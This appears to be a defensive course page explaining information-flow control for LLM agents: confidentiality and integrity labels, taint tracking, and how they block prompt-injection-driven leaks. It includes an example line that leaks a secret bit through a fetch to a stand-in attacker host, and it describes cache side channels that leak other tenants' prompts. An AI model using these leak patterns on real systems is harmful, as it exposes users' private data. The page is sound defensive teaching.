<!-- asp:meta id=F17 level=201 status=reviewed last_reviewed=2026-11 template=concept -->
# Information-flow control, made intuitive

> **ASP-F17** · 🟡 201 · Status: ✅ Reviewed · Last reviewed: 2026-11

## TL;DR

**Access control** decides who can read a file right now; **Information-Flow Control (IFC)** tracks where that data is allowed to travel *after* it has been read. Every piece of data carries a **confidentiality label** (how secret it is) and an **integrity label** (how trustworthy it is), enforced deterministically outside the LLM (`K07`, `K08`, `K13`).

## 🧠 Everyday analogy

Access control is checking your badge at a lab door. **IFC is ultraviolet ink stamped on every classified paper:** if you copy one paragraph from a `SECRET` memo onto a sticky note, the sticky note automatically glows `SECRET` too — so the mailroom scanner stops you from mailing it outside, no matter how politely you rephrase it.

## The picture

```mermaid
flowchart LR
    classDef trusted fill:#dafbe1,stroke:#1a7f37,color:#116329
    classDef secret fill:#fbefff,stroke:#8250df,color:#512a97
    classDef untrusted fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef control fill:#fff8c5,stroke:#9a6700,color:#4d2d00

    Priv["🟪 Private File<br/>C=SECRET · I=VERIFIED"]:::secret --> Mix["🧠 LLM Context / Output<br/>Join label: C=SECRET · I=UNTRUSTED"]:::untrusted
    Web["🟥 Web Page<br/>C=PUBLIC · I=UNTRUSTED"]:::untrusted --> Mix
    Mix -->|"attempts HTTP send"| Gate{"🟨 Deterministic IFC Gate<br/>Allow write-down or<br/>tainted tool call?"}:::control
    Gate -->|"Denied unless explicit<br/>trusted endorsement"| Drop["🛡️ Blocked before sink"]:::trusted
```

When confidential data mixes with untrusted input inside a prompt, the resulting state takes the **highest confidentiality** (`SECRET`) and **lowest integrity** (`UNTRUSTED`) of its inputs — blocking outbound leaks and sensitive actions deterministically.

## How it works

### 1 · Two labels instead of one

In Dorothy Denning's 1976 lattice model (`doi:10.1145/360051.360056`), labels combine along two independent axes:

1. **Confidentiality (`C`, Bell-LaPadula):** `PUBLIC < INTERNAL < SECRET`.
   - Core rule: **No write down** — data derived from `SECRET` inputs cannot flow to `PUBLIC` sinks (emails, PR comments, Markdown image URLs) without explicit declassification.
2. **Integrity (`I`, Biba):** `UNTRUSTED < VERIFIED < SYSTEM`.
   - Core rule: **No trust up** — `UNTRUSTED` inputs (external issues, web scrapes, unvetted RAG chunks) cannot steer high-integrity operations (SQL writes, shell calls, MCP tool approvals, memory writes) without **endorsement**.

### 2 · Dynamic taint tracking & control-flow side channels

When an agent runtime uses **taint tracking**, touching an untrusted page stains the session (`tainted = True`), or stains individual Python variables inside an interpreter (`CaMeL`, `K07`; `FIDES`, `K08`). Whenever two tagged values combine:

```text
label(A + B) = ( max_confidentiality(A, B),  min_integrity(A, B) )
```

**Important subtlety:** Data can also leak via **control flow** (`if secret_bit == 1: fetch("attacker.invalid/1")`) or **microarchitectural/cache side channels** — notably **cross-tenant LLM KV-cache / prefix-cache sharing** (`vLLM APC`, `SGLang RadixAttention`), where timing or eviction differences leak another tenant's secret system prompt or RAG prefix (`enforce per-tenant cache_salt or dedicated ACL prefill pools, or disable shared APC`, `D15`, `M04`). In `CaMeL` (§6.4 & §7, `arXiv:2503.18813`), standard data tracking alone misses conditional leaks; **STRICT mode** propagates dependencies from conditionals too, though timing channels require physical isolation.

### 3 · Declassification & endorsement (how real apps still stay useful)

A system that never lets high-C data out or low-I data in cannot send emails or summarize web pages. Real IFC systems place narrow, auditable gates at the edges:

- **Endorsement (raising integrity):** A Quarantined LLM (`K06`) reads an untrusted email into a strict, fixed enum or Pydantic schema (`sender_intent ∈ {"meeting", "spam"}`), stripping free-form instructions.
- **Declassification (lowering confidentiality):** A human explicitly reviews the exact destination and body (`D06`) or an explicit rule permits aggregate counts to leave while blocking raw records.

## 🤖 Why it matters for AI

- **Explains the Lethal Trifecta mathematically (`T04`):** Reading private files sets `C = SECRET`. Reading untrusted email sets `I = UNTRUSTED`. Sending externally attempts a simultaneous confidentiality write-down *and* integrity escalation — violating both IFC laws at once!
- **Powers modern "by-design" agent defenses:** **FIDES (`K08`)** brings formal C/I label propagation with selective hiding to AI agents; **CaMeL (`K07`)** tracks capability tags on extracted variables inside a custom interpreter; **Lab L04** lets you build a lightweight session taint tracker yourself in ~15 lines of Python.

## Common misconceptions

- **Misconception:** "Once we summarize or paraphrase a secret document with an LLM, it's no longer tainted." **Correction:** Paraphrasing preserves sensitive facts! Under IFC, any output produced while `SECRET` data is in context retains the `SECRET` confidentiality label (`B01`, `B11`).
- **Misconception:** "IFC eliminates every possible covert channel automatically." **Correction:** Simple data-flow labels catch direct copying (`x = read_secret(); send(x)`), whereas control-flow branching (`if secret.startswith("A"): call_tool_a()`) requires explicit control-flow dependency tracking (like CaMeL STRICT mode) or structural session splitting (`T04`).

## ✅ Check yourself

<details><summary>Question 1: If a prompt combines `C=PUBLIC, I=UNTRUSTED` web text with `C=SECRET, I=VERIFIED` customer PII, what is the join label?</summary>

`C = SECRET` (higher secrecy) and `I = UNTRUSTED` (lower trustworthiness) — meaning the output must neither leave to external sinks nor trigger privileged state changes.

</details>

<details><summary>Question 2: How does Bell-LaPadula differ from Biba?</summary>

**Bell-LaPadula** protects **confidentiality** (don't read above your clearance; don't write secrets down to lower sinks). **Biba** protects **integrity** (don't let untrusted data steer high-integrity processes without validation/endorsement).

</details>

<details><summary>Question 3: How does dynamic session taint tracking block the Lethal Trifecta (`T04`)?</summary>

By flipping a session flag outside the LLM (`saw_untrusted = True` or `saw_secret = True` and `saw_untrusted = True`) whenever tools return tagged data, and denying outbound egress sinks before execution once unsafe labels mix (`Lab L04`).

</details>

## Further reading

- [Dorothy E. Denning (May 1976), *A Lattice Model of Secure Information Flow*, CACM](https://doi.org/10.1145/360051.360056)
- [Costa et al. (May 2025), *FIDES: Securing AI Agents with Information-Flow Control* (`arXiv:2505.23643`)](https://arxiv.org/abs/2505.23643)
- [Debenedetti et al. (Mar 2025), *CaMeL: Defeating Prompt Injections by Design* (`arXiv:2503.18813`)](https://arxiv.org/abs/2503.18813)
- [K08 · FIDES](../07-defenses/techniques/K08-fides.md) · [K13 · Taint tracking & session labels](../07-defenses/techniques/K13-taint-tracking.md) · [Lab L04 · The lethal trifecta](../labs/L04-lethal-trifecta/README.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: F16 · Isolation & sandboxing](F16-isolation-sandboxing.md) · [📚 Part 1](README.md) · [Next: F18 · Cryptography & secrets essentials ➡](F18-crypto-secrets.md) · [🏠 Home](../README.md)
<!-- END:NAV -->
